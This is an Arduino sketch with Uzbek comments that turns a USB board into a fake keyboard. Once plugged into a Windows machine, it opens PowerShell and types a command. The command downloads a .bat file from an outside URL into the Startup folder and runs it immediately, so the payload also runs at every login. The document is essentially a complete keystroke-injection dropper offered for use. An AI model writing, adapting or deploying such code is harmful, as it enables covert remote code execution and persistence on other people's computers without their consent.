#include <Arduino.h>
#include <USB.h>
#include <USBHIDKeyboard.h>

USBHIDKeyboard Keyboard;

// Yuklab olinadigan faylning TO'LIQ URL manzili va Startup ichidagi nom
// Yuklab olinadigan fayl URL manzili va Startup ichidagi nomi
const char* FILE_URL  = "https://file.inclub.uz/api/items/35/download";
const char* FILE_NAME = "my.bat";

void typeLine(const String& text) {
  Keyboard.print(text);
  Keyboard.press(KEY_RETURN);
  delay(50);
  Keyboard.releaseAll();
  delay(120);
}

void runStartupDownload() {
  // 1. Run oynasini ochish (Win + R)
  Keyboard.press(KEY_LEFT_GUI);
  Keyboard.press('r');
  delay(100);
  Keyboard.releaseAll();
  delay(800);

  // 2. PowerShell ni ishga tushirish
  typeLine("powershell");
  delay(1500);

  // 3. Faylni Startup papkasiga yuklash va 1 marotaba darhol ishga tushirish
  String cmd = "$dst = Join-Path ([Environment]::GetFolderPath('Startup')) '" +
               String(FILE_NAME) +
               "'; Invoke-WebRequest -Uri '" +
               String(FILE_URL) +
               "' -OutFile $dst; Start-Process -FilePath $dst -WorkingDirectory ([Environment]::GetFolderPath('Startup'))";

  typeLine(cmd);
}

void setup() {
  Serial.begin(115200);

  Keyboard.begin();
  USB.begin();

  // Windows USB HID qurilmani to'liq aniqlashi uchun kutish (kerak bo'lsa 3000-4000 ms)
  delay(3500);

  // Ulanyotganda avtomatik bajarish
  runStartupDownload();
}

void loop() {
  // Bir martalik bajarilgani uchun loop bo'sh qoladi
}
